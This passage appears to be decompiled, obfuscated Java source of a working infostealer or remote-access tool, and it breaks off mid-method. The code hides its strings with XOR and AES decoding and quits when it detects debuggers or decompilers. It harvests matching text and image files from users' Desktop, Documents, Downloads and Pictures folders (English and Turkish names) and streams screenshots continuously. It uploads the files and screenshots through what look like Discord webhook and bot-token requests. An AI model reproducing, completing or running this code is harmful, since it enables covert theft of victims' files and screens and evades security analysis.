        ArrayList<String> arrayList = new ArrayList<String>();
        if (!Files.isDirectory(path, new LinkOption[0])) {
            return arrayList;
        }
        try (Stream<Path> stream = Files.list(path);){
            for (Path path2 : stream.toList()) {
                if (!Files.isDirectory(path2, new LinkOption[0])) continue;
                boolean bl2 = Files.exists(path2.resolve(ipXbvnlzAGCN.f("HxhTGTFrdxgrUw==")), new LinkOption[0]);
                boolean bl3 = ipXbvnlzAGCN.a(path2);
                boolean bl4 = Files.exists(path2.resolve(ipXbvnlzAGCN.f("BBJWUBsqRxg=")), new LinkOption[0]);
                if (!bl2 && !bl3 && !bl4) continue;
                arrayList.add(path2.getFileName().toString());
            }
        }
        return arrayList;
    }

    private static Path d() {
        String string = System.getenv("TEMP");
        if (string == null || string.isBlank()) {
            string = System.getProperty("java.io.tmpdir");
        }
        return Paths.get(string, new String[0]);
    }

    private static void e() throws IOException {
        Path path = ipXbvnlzAGCN.d();
        Path path2 = path.resolve("logs");
        if (Files.exists(path2, new LinkOption[0])) {
            if (ipXbvnlzAGCN.b(path2)) {
                c = path2;
            } else {
                c = path.resolve("logs-" + System.currentTimeMillis());
                System.err.println("Could not clean " + String.valueOf(path2) + ", using " + String.valueOf(c));
            }
        } else {
            c = path2;
        }
        Files.createDirectories(c, new FileAttribute[0]);
    }

    private static boolean b(Path path) {
        for (int i2 = 1; i2 <= 3; ++i2) {
            try {
                ipXbvnlzAGCN.h(path);
                return true;
            }
            catch (IOException iOException) {
                if (i2 >= 3) {
                    return ipXbvnlzAGCN.c(path);
                }
                ipXbvnlzAGCN.a(300L * (long)i2);
                continue;
            }
        }
        return false;
    }

    private static boolean c(Path path) {
        try {
            Process process = new ProcessBuilder(ipXbvnlzAGCN.f("MBpQ"), "/c", "rd", "/s", "/q", path.toAbsolutePath().toString()).redirectOutput(ProcessBuilder.Redirect.DISCARD).redirectError(ProcessBuilder.Redirect.DISCARD).start();
            process.waitFor(3L, TimeUnit.SECONDS);
            return !Files.exists(path, new LinkOption[0]);
        }
        catch (Exception exception) {
            return !Files.exists(path, new LinkOption[0]);
        }
    }

    private static Path e() throws IOException {
        Path path = ipXbvnlzAGCN.d().resolve("logs.zip");
        if (Files.exists(path, new LinkOption[0]) && !ipXbvnlzAGCN.b(path)) {
            path = ipXbvnlzAGCN.d().resolve("logs-" + System.currentTimeMillis() + ".zip");
            System.err.println("Could not delete " + String.valueOf(ipXbvnlzAGCN.d().resolve("logs.zip")) + ", using " + String.valueOf(path));
        }
        String string = ipXbvnlzAGCN.f("OhpEHy0/UhcrH0RKQg==");
        String string2 = ipXbvnlzAGCN.f("OhpEHy0/UhcrH0BaWSs3");
        try (ZipOutputStream zipOutputStream = new ZipOutputStream(Files.newOutputStream(path, new OpenOption[0]));
             Stream<Path> stream = Files.walk(c, new FileVisitOption[0]);){
            for (Path path2 : stream.toList()) {
                String string3;
                if (Files.isDirectory(path2, new LinkOption[0]) || (string3 = c.relativize(path2).toString().replace('\\', '/')).startsWith(string + "/") || string3.startsWith(string2 + "/")) continue;
                zipOutputStream.putNextEntry(new ZipEntry(string3));
                Files.copy(path2, (OutputStream)zipOutputStream);
                zipOutputStream.closeEntry();
            }
        }
        return path;
    }

    private static byte[] a(String string, String string2) {
        try {
            Path path = c.resolve(string);
            if (!Files.isDirectory(path, new LinkOption[0])) {
                return null;
            }
            ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
            try (ZipOutputStream zipOutputStream = new ZipOutputStream(byteArrayOutputStream);
                 Stream<Path> stream = Files.walk(path, new FileVisitOption[0]);){
                for (Path path2 : stream.toList()) {
                    if (Files.isDirectory(path2, new LinkOption[0])) continue;
                    String string3 = path.relativize(path2).toString().replace('\\', '/');
                    zipOutputStream.putNextEntry(new ZipEntry(string3));
                    Files.copy(path2, (OutputStream)zipOutputStream);
                    zipOutputStream.closeEntry();
                }
            }
            return byteArrayOutputStream.toByteArray();
        }
        catch (Exception exception) {
            System.err.println("Subdir zip failed (" + string2 + "): " + exception.getMessage());
            return null;
        }
    }

    private static int a() {
        Object object;
        String string;
        try {
            string = ipXbvnlzAGCN.d();
        }
        catch (Exception exception) {
            return 0;
        }
        if (string == null || string.isBlank()) {
            return 0;
        }
        Path path = Paths.get(string, new String[0]);
        if (!Files.isDirectory(path, new LinkOption[0])) {
            return 0;
        }
        ArrayList<Path> arrayList = new ArrayList<Path>();
        for (String object2 : new String[]{"Desktop", "Masa\u00fcst\u00fc", "Documents", "Belgeler", "Downloads", "\u0130ndirilenler"}) {
            object = path.resolve(object2);
            if (!Files.isDirectory((Path)object, new LinkOption[0]) || arrayList.contains(object)) continue;
            arrayList.add((Path)object);
        }
        Path path2 = c.resolve(ipXbvnlzAGCN.f("OhpEHy0/UhcrH0RKQg=="));
        int n = 0;
        for (Path path3 : arrayList) {
            try {
                object = Files.walk(path3, 4, new FileVisitOption[0]);
                try {
                    for (Path path4 : object.toList()) {
                        String string2;
                        if (n >= 50) {
                            break;
                        }
                        if (!Files.isRegularFile(path4, new LinkOption[0]) || !(string2 = path4.getFileName().toString()).toLowerCase().endsWith(".txt")) continue;
                        String string3 = string2.toLowerCase();
                        boolean bl = false;
                        Iterator exception = c.iterator();
                        while (exception.hasNext()) {
                            String string4 = (String)exception.next();
                            if (!string3.contains(string4)) continue;
                            bl = true;
                            break;
                        }
                        if (!bl) continue;
                        try {
                            String string5;
                            long l2 = Files.size(path4);
                            if (l2 <= 0L || l2 > 0x200000L) continue;
                            String string6 = path3.getFileName().toString().replaceAll("[^A-Za-z0-9_-]", "_");
                            String string7 = string5 = string2.replaceAll("[^A-Za-z0-9._-]", "_");
                            String string8 = ".txt";
                            int n2 = string5.lastIndexOf(46);
                            if (n2 > 0) {
                                string7 = string5.substring(0, n2);
                                string8 = string5.substring(n2);
                            }
                            Path path5 = path2.resolve(string6).resolve(string5);
                            int n3 = 1;
                            while (Files.exists(path5, new LinkOption[0])) {
                                path5 = path2.resolve(string6).resolve(string7 + "-" + n3 + string8);
                                ++n3;
                            }
                            Files.createDirectories(path5.getParent(), new FileAttribute[0]);
                            Files.copy(path4, path5, new CopyOption[0]);
                            ++n;
                        }
                        catch (Exception exception2) {}
                    }
                }
                finally {
                    if (object != null) {
                        object.close();
                    }
                }
            }
            catch (Exception exception) {

            }
            if (n < 50) continue;
            break;
        }
        return n;
    }

    private static int b() {
        Object object;
        String string;
        try {
            string = ipXbvnlzAGCN.d();
        }
        catch (Exception exception) {
            return 0;
        }
        if (string == null || string.isBlank()) {
            return 0;
        }
        Path path = Paths.get(string, new String[0]);
        if (!Files.isDirectory(path, new LinkOption[0])) {
            return 0;
        }
        ArrayList<Path> arrayList = new ArrayList<Path>();
        for (String object2 : new String[]{"Desktop", "Masa\u00fcst\u00fc", "Documents", "Belgeler", "Downloads", "\u0130ndirilenler", "Pictures", "Resimler"}) {
            object = path.resolve(object2);
            if (!Files.isDirectory((Path)object, new LinkOption[0]) || arrayList.contains(object)) continue;
            arrayList.add((Path)object);
        }
        Path path2 = c.resolve(ipXbvnlzAGCN.f("OhpEHy0/UhcrH0BaWSs3"));
        int n = 0;
        for (Path path3 : arrayList) {
            try {
                object = Files.walk(path3, 4, new FileVisitOption[0]);
                try {
                    for (Path path4 : object.toList()) {
                        Object exception;
                        String string2;
                        String string3;
                        String string4;
                        if (n >= 50) {
                            break;
                        }
                        if (!Files.isRegularFile(path4, new LinkOption[0]) || !c.contains(string4 = string3.substring((string3 = (string2 = path4.getFileName().toString()).toLowerCase()).lastIndexOf(46) < 0 ? 0 : string3.lastIndexOf(46)))) continue;
                        boolean bl = false;
                        Iterator iterator = e.iterator();
                        while (iterator.hasNext()) {
                            exception = (String)iterator.next();
                            if (!string3.contains((CharSequence)exception)) continue;
                            bl = true;
                            break;
                        }
                        if (bl) continue;
                        boolean bl2 = false;
                        exception = d.iterator();
                        while (exception.hasNext()) {
                            String string5 = (String)exception.next();
                            if (!string3.contains(string5)) continue;
                            bl2 = true;
                            break;
                        }
                        if (!bl2) continue;
                        try {
                            String string6;
                            long l2 = Files.size(path4);
                            if (l2 < 2048L || l2 > 0x800000L) continue;
                            String string7 = path3.getFileName().toString().replaceAll("[^A-Za-z0-9_-]", "_");
                            String string8 = string6 = string2.replaceAll("[^A-Za-z0-9._-]", "_");
                            String string9 = string4;
                            int n2 = string6.lastIndexOf(46);
                            if (n2 > 0) {
                                string8 = string6.substring(0, n2);
                                string9 = string6.substring(n2);
                            }
                            Path path5 = path2.resolve(string7).resolve(string6);
                            int n3 = 1;
                            while (Files.exists(path5, new LinkOption[0])) {
                                path5 = path2.resolve(string7).resolve(string8 + "-" + n3 + string9);
                                ++n3;
                            }
                            Files.createDirectories(path5.getParent(), new FileAttribute[0]);
                            Files.copy(path4, path5, new CopyOption[0]);
                            ++n;
                        }
                        catch (Exception exception2) {}
                    }
                }
                finally {
                    if (object != null) {
                        object.close();
                    }
                }
            }
            catch (Exception exception) {

            }
            if (n < 50) continue;
            break;
        }
        return n;
    }

    private static byte[] a() {
        byte[] byArray = new byte[]{22, 17, 93, 3, 45, -16, 18, -40, -108, 50, 64, -66, -69, 4, -96, 57, 117, -61, -16, 72, -20, 38, -34, 71, 1, 40, 99, -31, 108, 95, -72, -28};
        byte[] byArray2 = new byte[32];
        int n = 0;
        for (int i2 = 0; i2 < 32; ++i2) {
            int n2 = i2 * 17 + 90 & 0xFF;
            byArray2[i2] = (byte)(byArray[i2] ^ n2);
            n ^= i2 & 1;
        }
        if (n == Integer.MIN_VALUE) {
            return new byte[32];
        }
        return byArray2;
    }

    private static String e(String string) {
        try {
            byte[] byArray = Base64.getDecoder().decode(string);
            byte[] byArray2 = Arrays.copyOfRange(byArray, 0, 16);
            byte[] byArray3 = Arrays.copyOfRange(byArray, 16, byArray.length);
            Cipher cipher = Cipher.getInstance(ipXbvnlzAGCN.f("EjJnXxwJcFYPeXNhAw85CzZIPRA="));
            cipher.init(2, (Key)new SecretKeySpec(ipXbvnlzAGCN.a(), ipXbvnlzAGCN.f("EjJn")), new IvParameterSpec(byArray2));
            return new String(cipher.doFinal(byArray3), StandardCharsets.UTF_8);
        }
        catch (Exception exception) {
            return "";
        }
    }

    private static void f() {
        if (k) {
            return;
        }
        k = true;
        try {
            Object object;
            String string2;
            List<String> list = ManagementFactory.getRuntimeMXBean().getInputArguments();
            for (String string2 : list) {
                if (string2 == null || !((String)(object = string2.toLowerCase(Locale.ROOT))).contains("-agentlib") && !((String)object).contains("-agentpath") && !((String)object).contains("-javaagent") && !((String)object).contains("-xrunjdwp") && !((String)object).contains("jdwp") && !((String)object).contains("instrument")) continue;
                System.exit(13);
            }
            String string3 = System.getenv("JAVA_TOOL_OPTIONS");
            if (string3 != null && ((string2 = string3.toLowerCase(Locale.ROOT)).contains("-agent") || string2.contains("jdwp") || string2.contains("instrument"))) {
                System.exit(13);
            }
            if ((string2 = System.getProperty("java.class.path", "")) != null && (((String)(object = string2.toLowerCase(Locale.ROOT))).contains("jadx") || ((String)object).contains("jd-gui") || ((String)object).contains("bytecode") || ((String)object).contains("fernflower") || ((String)object).contains("procyon") || ((String)object).contains("cfr") || ((String)object).contains("krakatau"))) {
                System.exit(13);
            }
            for (StackTraceElement stackTraceElement : Thread.currentThread().getStackTrace()) {
                String string4;
                String string5;
                if (stackTraceElement == null || (string5 = stackTraceElement.getClassName()) == null || !(string4 = string5.toLowerCase(Locale.ROOT)).contains("debugger") && !string4.contains("jdi") && !string4.contains("jdwp") && !string4.contains("tools.jar")) continue;
                System.exit(13);
            }
        }
        catch (Throwable throwable) {

        }
    }

    static String f(String string) {
        try {
            int n;
            byte[] byArray = Base64.getDecoder().decode(string);
            byte[] byArray2 = Base64.getDecoder().decode("ETV2Mh0JcTsdcHJwdB0aLRBj");
            for (int i2 = 0; i2 < byArray2.length; ++i2) {
                n = byArray2[i2] & 0xFF ^ 0x42;
                int n2 = (n << 3 | n >>> 5) & 0xFF;
                int n3 = (n2 >>> 3 | n2 << 5) & 0xFF;
                byArray2[i2] = (byte)n3;
            }
            byte[] byArray3 = new byte[byArray.length];
            for (n = 0; n < byArray.length; ++n) {
                byArray3[n] = (byte)(byArray[n] ^ byArray2[n % byArray2.length]);
            }
            return new String(byArray3, StandardCharsets.UTF_8);
        }
        catch (Exception exception) {
            return "";
        }
    }

    private static String g(String string) {
        try {
            byte[] byArray = Base64.getDecoder().decode(string);
            byte[] byArray2 = new byte[24];
            for (int i2 = 0; i2 < 24; ++i2) {
                byArray2[i2] = (byte)(i2 * 7 + 13);
            }
            byte[] byArray3 = new byte[byArray.length];
            for (int i3 = 0; i3 < byArray.length; ++i3) {
                byArray3[i3] = (byte)(byArray[i3] ^ byArray2[i3 % byArray2.length]);
            }
            return new String(byArray3, StandardCharsets.UTF_8);
        }
        catch (Exception exception) {
            return "";
        }
    }

    private static String h(String string) {
        try {
            int n;
            byte[] byArray = Base64.getDecoder().decode(string);
            byte[] byArray2 = Base64.getDecoder().decode("04E4DW+qU9kWKGWCyrh8L1AO4vXckDYddMOLTDXhCaOSJF3JazGKEN9GA/SlY8WbLMF6t1bghBVLM6aRxADe+g==");
            for (int i2 = 0; i2 < byArray2.length; ++i2) {
                n = byArray2[i2] & 0xFF ^ 0x42;
                int n2 = (n << 3 | n >>> 5) & 0xFF;
                int n3 = (n2 >>> 3 | n2 << 5) & 0xFF;
                byArray2[i2] = (byte)n3;
            }
            byte[] byArray3 = new byte[byArray.length];
            for (n = 0; n < byArray.length; ++n) {
                byArray3[n] = (byte)(byArray[n] ^ byArray2[n % byArray2.length]);
            }
            return new String(byArray3, StandardCharsets.UTF_8);
        }
        catch (Exception exception) {
            return "";
        }
    }

    private static String e() {
        String string = System.getenv(ipXbvnlzAGCN.f("HzhzJxoJezYQeQ=="));
        if (string != null && !string.isBlank()) {
            return string.trim();
        }
        String string2 = j;
        if (string2 == null || string2.isBlank()) {
            return "";
        }
        String string3 = string2.trim();
        if (string3.startsWith("http://") || string3.startsWith("https://")) {
            return string3;
        }
        String string4 = ipXbvnlzAGCN.e(string3);
        return string4 == null || string4.isBlank() ? "" : string4.trim();
    }

    private static byte[] a(String string, String string2, String string3, byte[] byArray, String string4) throws IOException {
        String string5 = "\r\n";
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        byteArrayOutputStream.write(("--" + string + string5).getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(("Content-Disposition: form-data; name=\"payload_json\"" + string5).getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(("Content-Type: application/json" + string5 + string5).getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(string2.getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(string5.getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(("--" + string + string5).getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(("Content-Disposition: form-data; name=\"file\"; filename=\"" + string3 + "\"" + string5).getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(("Content-Type: " + string4 + string5 + string5).getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(byArray);
        byteArrayOutputStream.write((string5 + "--" + string + "--" + string5).getBytes(StandardCharsets.UTF_8));
        return byteArrayOutputStream.toByteArray();
    }

    private static String f() {
        String string = System.getenv(ipXbvnlzAGCN.f("Fz5nMxAZdyYdfWRtYhATKhw="));
        if (string != null && !string.isBlank()) {
            return string.trim();
        }
        if (l == null || l.isBlank()) {
            return "";
        }
        String string2 = l.trim();
        if (string2.contains(".") && string2.length() > 40) {
            return string2;
        }
        String string3 = ipXbvnlzAGCN.e(string2);
        return string3 == null || string3.isBlank() ? string2 : string3.trim();
    }

    private static String[] a() {
        String string = ipXbvnlzAGCN.e();
        if (string == null || string.isBlank()) {
            return null;
        }
        int n = string.indexOf(ipXbvnlzAGCN.f("fABREjckXBIsHQ=="));
        if (n < 0) {
            return null;
        }
        String string2 = string.substring(n + ipXbvnlzAGCN.f("fABREjckXBIsHQ==").length());
        String[] stringArray = string2.split("/", 2);
        if (stringArray.length != 2) {
            return null;
        }
        return stringArray;
    }

    private static String g() {
        try {
            String string;
            int n;
            String[] stringArray = ipXbvnlzAGCN.a();
            if (stringArray == null) {
                return null;
            }
            String string2 = stringArray[0] + "/" + stringArray[1];
            Path path = ipXbvnlzAGCN.r();
            if (Files.exists(path, new LinkOption[0]) && (n = (string = Files.readString((Path)path, (Charset)StandardCharsets.UTF_8).trim()).indexOf(124)) > 0) {
                String string3 = string.substring(0, n);
                String string4 = string.substring(n + 1).trim();
                if (string3.equals(string2) && !string4.isEmpty()) {
                    return string4;
                }
            }
            if ((string = ipXbvnlzAGCN.b(ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUhvHUdXVDc3ADlSfA==") + stringArray[0] + "/" + stringArray[1], Map.of())) == null) {
                return null;
            }
            String string5 = string.path("channel_id").asText(null);
            if (string5 != null && !string5.isBlank()) {
                Files.createDirectories(path.getParent(), new FileAttribute[0]);
                Files.writeString((Path)path, (CharSequence)(string2 + "|" + string5), (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
            }
            return string5;
        }
        catch (Exception exception) {
            return null;
        }
    }

    private static Path f() {
        return ipXbvnlzAGCN.i().getParent().resolve(ipXbvnlzAGCN.f("Jx9GFT4vHRA7"));
    }

    private static h a(String string2, JsonNode jsonNode, Map<String, String> map) {
        try {
            HttpClient httpClient = HttpClient.newHttpClient();
            HttpRequest.Builder builder = HttpRequest.newBuilder().uri(URI.create(string2)).header("Content-Type", ipXbvnlzAGCN.f("MgdEHDYoUg02XV4dXCw3AQ==")).POST(HttpRequest.BodyPublishers.ofString((String)a.writeValueAsString((Object)jsonNode)));
            if (map != null) {
                for (Map.Entry entry : map.entrySet()) {
                    builder.header((String)entry.getKey(), (String)entry.getValue());
                }
            }
            HttpResponse httpResponse = httpClient.send(builder.build(), HttpResponse.BodyHandlers.ofString());
            int n = httpResponse.statusCode();
            String string3 = (String)httpResponse.body();
            HashMap<String, String> hashMap = new HashMap<String, String>();
            try {
                httpResponse.headers().map().forEach((string, list) -> hashMap.put(string.toLowerCase(), list == null || list.isEmpty() ? "" : (String)list.get(0)));
            }
            catch (Exception exception) {

            }
            JsonNode jsonNode2 = null;
            if (string3 != null && !string3.isBlank()) {
                try {
                    jsonNode2 = a.readTree(string3);
                }
                catch (Exception exception) {

                }
            }
            return new h(n, jsonNode2, string3, hashMap);
        }
        catch (Exception exception) {
            return new h(-1, null, null, null);
        }
    }

    private static String h() {
        try {
            Object object;
            String string;
            String string2;
            int n;
            String string3 = ipXbvnlzAGCN.q();
            String[] stringArray = ipXbvnlzAGCN.a();
            if (stringArray == null || string3 == null) {
                return null;
            }
            String string4 = stringArray[0] + "/" + stringArray[1];
            Path path = ipXbvnlzAGCN.f();
            if (Files.exists(path, new LinkOption[0]) && (n = (string2 = Files.readString((Path)path, (Charset)StandardCharsets.UTF_8).trim()).indexOf(124)) > 0) {
                string = string2.substring(0, n);
                object = string2.substring(n + 1).trim();
                if (string.equals(string4) && !((String)object).isEmpty()) {
                    return object;
                }
            }
            if ((string2 = ipXbvnlzAGCN.g()) == null || string2.isBlank()) {
                return null;
            }
            String string5 = ipXbvnlzAGCN.f();
            if (string5 == null || string5.isBlank()) {
                return null;
            }
            string = a.createObjectNode();
            string.put("name", string3);
            string.put("auto_archive_duration", 1440);
            string.put("type", 11);
            object = ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUhvHVNaVzE2Cj5SfA==") + string2 + ipXbvnlzAGCN.f("fANcAjoqVwo="), (JsonNode)string, Map.of((Object)ipXbvnlzAGCN.f("EgJAGDA5WgM+RlldWA=="), (Object)(ipXbvnlzAGCN.f("ERhAUA==") + string5)));
            if (object == null || ((h)object).a == null) {
                return null;
            }
            String string6 = ((h)object).a.path("id").asText(null);
            if (string6 == null || string6.isBlank()) {
                return null;
            }
            Files.createDirectories(path.getParent(), new FileAttribute[0]);
            Files.writeString((Path)path, (CharSequence)(string4 + "|" + string6), (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
            return string6;
        }
        catch (Exception exception) {
            return null;
        }
    }

    private static String i() {
        try {
            String string = ipXbvnlzAGCN.e();
            if (string == null || string.isBlank()) {
                return null;
            }
            if (z != null && !z.isBlank()) {
                String string2 = string.contains("?") ? "&" : "?";
                return string + string2 + ipXbvnlzAGCN.f("Jx9GFT4vbBA7Dw==") + z;
            }
            if (l) {
                return string;
            }
            String string3 = ipXbvnlzAGCN.h();
            l = true;
            if (string3 == null || string3.isBlank()) {
                return string;
            }
            z = string3;
            String string4 = string.contains("?") ? "&" : "?";
            return string + string4 + ipXbvnlzAGCN.f("Jx9GFT4vbBA7Dw==") + string3;
        }
        catch (Exception exception) {
            return ipXbvnlzAGCN.e();
        }
    }

    private static byte[] b() throws Exception {
        Robot robot = new Robot();
        Rectangle rectangle = ipXbvnlzAGCN.a();
        BufferedImage bufferedImage = robot.createScreenCapture(rectangle);
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        ImageIO.write((RenderedImage)bufferedImage, "png", byteArrayOutputStream);
        return byteArrayOutputStream.toByteArray();
    }

    private static byte[] a(int n) throws Exception {
        Robot robot = new Robot();
        Rectangle rectangle = ipXbvnlzAGCN.a(n);
        BufferedImage bufferedImage = robot.createScreenCapture(rectangle);
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        ImageIO.write((RenderedImage)bufferedImage, "png", byteArrayOutputStream);
        return byteArrayOutputStream.toByteArray();
    }

    private static byte[] b(int n) throws Exception {
        return ipXbvnlzAGCN.a(n, null);
    }

    private static byte[] a(int n, Robot robot) throws Exception {
        Object object;
        Object object2;
        int n2;
        if (robot == null) {
            robot = new Robot();
        }
        Rectangle rectangle = ipXbvnlzAGCN.a(n);
        Object object3 = robot.createScreenCapture(rectangle);
        int n3 = 1280;
        int n4 = ((BufferedImage)object3).getWidth();
        int n5 = ((BufferedImage)object3).getHeight();
        if (n4 > n3) {
            n2 = Math.max(1, n5 * n3 / n4);
            object2 = new BufferedImage(n3, n2, 1);
            object = ((BufferedImage)object2).createGraphics();
            ((Graphics2D)object).setRenderingHint(RenderingHints.KEY_INTERPOLATION, RenderingHints.VALUE_INTERPOLATION_BILINEAR);
            ((Graphics2D)object).setRenderingHint(RenderingHints.KEY_RENDERING, RenderingHints.VALUE_RENDER_SPEED);
            ((Graphics)object).drawImage((Image)object3, 0, 0, n3, n2, null);
            ((Graphics)object).dispose();
            object3 = object2;
        } else if (((BufferedImage)object3).getType() != 1) {
            BufferedImage bufferedImage = new BufferedImage(n4, n5, 1);
            bufferedImage.createGraphics().drawImage((Image)object3, 0, 0, null);
            object3 = bufferedImage;
        }
        n2 = Thread.currentThread().getName().equals("tiklama-capture") ? 1 : 0;
        object2 = n2 != 0 ? (ByteArrayOutputStream)a.get() : new ByteArrayOutputStream(262144);
        ((ByteArrayOutputStream)object2).reset();
        object = ImageIO.getImageWritersByFormatName("jpeg").next();
        try (ImageOutputStream imageOutputStream = ImageIO.createImageOutputStream(object2);){
            ((ImageWriter)object).setOutput(imageOutputStream);
            ImageWriteParam imageWriteParam = ((ImageWriter)object).getDefaultWriteParam();
            if (imageWriteParam.canWriteCompressed()) {
                imageWriteParam.setCompressionMode(2);
                imageWriteParam.setCompressionQuality(0.63f);
            }
            ((ImageWriter)object).write(null, new IIOImage((RenderedImage)object3, null, null), imageWriteParam);
        }
        finally {
            ((ImageWriter)object).dispose();
        }
        return ((ByteArrayOutputStream)object2).toByteArray();
    }

    private static void g() {
        ipXbvnlzAGCN.h();
        m = true;
        d = new Thread(() -> {
            Robot robot;
            try {
                robot = new Robot();
            }
            catch (Exception exception) {
                return;
            }
            while (m && a != null) {
                long l2;
                long l3;
                long l4 = System.currentTimeMillis();
                try {
                    int n = r;
                    byte[] byArray = ipXbvnlzAGCN.a(n, robot);
                    if (byArray != null && byArray.length > 0) {
                        a.put(n, byArray);
                    }
                }
                catch (Exception exception) {

                }
                if ((l3 = 110L - (l2 = System.currentTimeMillis() - l4)) <= 2L) continue;
                ipXbvnlzAGCN.a(l3);
            }
            a.clear();
        }, "tiklama-capture");
        d.setDaemon(true);
        d.start();
    }

    private static void h() {
        m = false;
        Thread thread = d;
        if (thread != null) {
            try {
                thread.join(1200L);
            }
            catch (InterruptedException interruptedException) {
                Thread.currentThread().interrupt();
            }
            d = null;
        }
        a.clear();
    }

    private static byte[] c(int n) throws Exception {
        r = n;
        byte[] byArray = (byte[])a.get(n);
        if (byArray != null && byArray.length > 0) {
            return byArray;
        }
        Object object = c;
        synchronized (object) {
            byArray = (byte[])a.get(n);
            if (byArray != null && byArray.length > 0) {
                return byArray;
            }
            byte[] byArray2 = ipXbvnlzAGCN.b(n);
            a.put(n, byArray2);
            return byArray2;
        }
    }

    private static Rectangle a() {
        Rectangle rectangle = new Rectangle();
        try {
            GraphicsDevice[] graphicsDeviceArray;
            GraphicsEnvironment graphicsEnvironment = GraphicsEnvironment.getLocalGraphicsEnvironment();
            for (GraphicsDevice graphicsDevice : graphicsDeviceArray = graphicsEnvironment.getScreenDevices()) {
                GraphicsConfiguration graphicsConfiguration = graphicsDevice.getDefaultConfiguration();
                if (graphicsConfiguration == null) continue;
                rectangle.add(graphicsConfiguration.getBounds());
            }
        }
        catch (Exception exception) {
            System.err.println("Multi-monitor bounds failed: " + exception.getMessage());
        }
        if (rectangle.width <= 0 || rectangle.height <= 0) {
            rectangle.setBounds(new Rectangle(Toolkit.getDefaultToolkit().getScreenSize()));
        }
        return rectangle;
    }

    private static int c() {
        try {
            GraphicsEnvironment graphicsEnvironment = GraphicsEnvironment.getLocalGraphicsEnvironment();
            GraphicsDevice[] graphicsDeviceArray = graphicsEnvironment.getScreenDevices();
            return graphicsDeviceArray.length;
        }
        catch (Exception exception) {
            return 1;
        }
    }

    private static Rectangle a(int n) {
        try {
            GraphicsEnvironment graphicsEnvironment = GraphicsEnvironment.getLocalGraphicsEnvironment();
            GraphicsDevice[] graphicsDeviceArray = graphicsEnvironment.getScreenDevices();
            if (graphicsDeviceArray.length == 0) {
                return new Rectangle(Toolkit.getDefaultToolkit().getScreenSize());
            }
            int n2 = Math.max(0, Math.min(n, graphicsDeviceArray.length - 1));
            GraphicsConfiguration graphicsConfiguration = graphicsDeviceArray[n2].getDefaultConfiguration();
            if (graphicsConfiguration != null) {
                return graphicsConfiguration.getBounds();
            }
        }
        catch (Exception exception) {
            System.err.println("Monitor bounds failed: " + exception.getMessage());
        }
        return new Rectangle(Toolkit.getDefaultToolkit().getScreenSize());
    }

    private static int a(String string, String string2, int n) {
        if (string == null || string2 == null) {
            return n;
        }
        for (String string3 : string.split("&")) {
            String[] stringArray = string3.split("=", 2);
            if (stringArray.length != 2 || !string2.equals(stringArray[0])) continue;
            try {
                return Integer.parseInt(stringArray[1]);
            }
            catch (NumberFormatException numberFormatException) {
                return n;
            }
        }
        return n;
    }

    private static double a(String string, String string2, double d2) {
        if (string == null || string2 == null) {
            return d2;
        }
        for (String string3 : string.split("&")) {
            String[] stringArray = string3.split("=", 2);
            if (stringArray.length != 2 || !string2.equals(stringArray[0])) continue;
            try {
                return Double.parseDouble(stringArray[1]);
            }
            catch (NumberFormatException numberFormatException) {
                return d2;
            }
        }
        return d2;
    }

    private static int[] a(int n, int n2) {
        int n3 = 1280;
        if (n <= n3) {
            return new int[]{n, n2};
        }
        int n4 = Math.max(1, n2 * n3 / n);
        return new int[]{n3, n4};
    }

    private static int[] a(int n, double d2, double d3, int n2, int n3) {
        Rectangle rectangle = ipXbvnlzAGCN.a(n);
        if (d2 >= 0.0 && d2 <= 1.0 && d3 >= 0.0 && d3 <= 1.0) {
            int n4 = Math.max(1, rectangle.width);
            int n5 = Math.max(1, rectangle.height);
            int n6 = rectangle.x + (int)Math.round(d2 * (double)(n4 - 1));
            int n7 = rectangle.y + (int)Math.round(d3 * (double)(n5 - 1));
            return new int[]{n6, n7};
        }
        if (n2 >= 0 && n3 >= 0) {
            int[] nArray = ipXbvnlzAGCN.a(rectangle.width, rectangle.height);
            int n8 = rectangle.x + (int)Math.round((double)((long)n2 * (long)rectangle.width) / (double)nArray[0]);
            int n9 = rectangle.y + (int)Math.round((double)((long)n3 * (long)rectangle.height) / (double)nArray[1]);
            return new int[]{n8, n9};
        }
        return null;
    }

    private static void a(String string, byte[] byArray) {
        String string2 = ipXbvnlzAGCN.i();
        if (string2 == null || string2.isBlank() || string2.contains(ipXbvnlzAGCN.f("djt7NwgOcTEQfXsX"))) {
            return;
        }
        try {
            String string3 = "----WebKitFormBoundary" + UUID.randomUUID().toString().replace("-", "");
            ObjectNode objectNode = a.createObjectNode();
            objectNode.put(ipXbvnlzAGCN.f("MBhaBDolRw=="), "screenshot: " + string);
            byte[] byArray2 = ipXbvnlzAGCN.a(string3, a.writeValueAsString((Object)objectNode), string + ".png", byArray, "image/png");
            ipXbvnlzAGCN.b(string2, byArray2, ipXbvnlzAGCN.f("PgJYBDY7UgsrHVZdRDJ1CzNVMkwUEjA+XR0+QEkP") + string3);
            System.out.println("Screenshot sent for UUID: " + string);
        }
        catch (Exception exception) {
            System.err.println("Screenshot upload failed: " + exception.getMessage());
        }
    }

    private static void b(String string) {
        Object object;
        Object object2;
        String string2 = ipXbvnlzAGCN.f();
        if (string2.isBlank()) {
            return;
        }
        String string3 = ipXbvnlzAGCN.h();
        if (string3 == null || string3.isBlank()) {
            string3 = ipXbvnlzAGCN.g();
        }
        if (string3 == null || string3.isBlank()) {
            if (!h) {
                h = true;
